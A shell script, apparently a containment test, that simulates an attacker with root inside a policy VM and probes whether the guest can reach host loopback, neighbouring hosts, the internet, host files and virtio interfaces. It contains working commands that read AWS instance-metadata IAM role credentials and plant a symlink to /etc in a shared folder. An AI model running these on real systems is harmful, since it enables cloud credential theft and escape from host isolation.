#!/bin/sh
# Simulates an attacker with root code execution inside the policy VM (i.e. after exploiting Box).
mount -t tmpfs tmpfs /tmp; mkdir -p /handoff /w; mount -t virtiofs handoff /handoff; mount -t virtiofs work /w 2>/dev/null
echo "1. host processes visible?        $(ls /proc | grep -c '^[0-9]') pids (guest only)"
echo "2. host loopback via gateway IP:  $(curl -s -m 3 http://$(ip r | awk '/default/{print $3}'):18080/secret.txt || echo blocked)"
echo "3. host loopback 127.0.0.1:       $(curl -s -m 3 http://127.0.0.1:18080/secret.txt || echo blocked)"
T=$(curl -s -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token)
R=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/)
echo "4. IMDS role creds:               role=$R keyid=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/$R | sed -n 's/.*"AccessKeyId" : "\(....\).*/\1.../p')"
echo "5. VPC neighbor (host's subnet):  $(curl -s -m 3 -o /dev/null -w '%{http_code}' http://$(ip r | awk '/default/{print $3}')/ || echo no-answer)"
echo "6. internet:                      $(curl -s -m 5 -o /dev/null -w '%{http_code}' https://example.com/)"
echo "7. host files reachable: rootfs share (rw), handoff (rw), workspace (rw):"
echo "   escape via ..: $(ls /handoff/../ | head -3 | tr '\n' ' ')(guest's own /)"
ln -sfn /etc /handoff/evil 2>/dev/null && echo "   planted symlink /handoff/evil -> /etc (host follows it if host code is careless)"
echo "8. can it reach the agent VM?     only via the vsock bridges it already serves"
echo "9. host unix sockets: $(ls /tmp/pair 2>&1 | head -1) (host paths are not in the guest's namespace)"
echo "10. kernel interfaces to host VMM: $(ls /sys/bus/virtio/devices | wc -l) virtio devices: $(for d in /sys/bus/virtio/devices/*; do cat $d/device; done | tr '\n' ' ')"
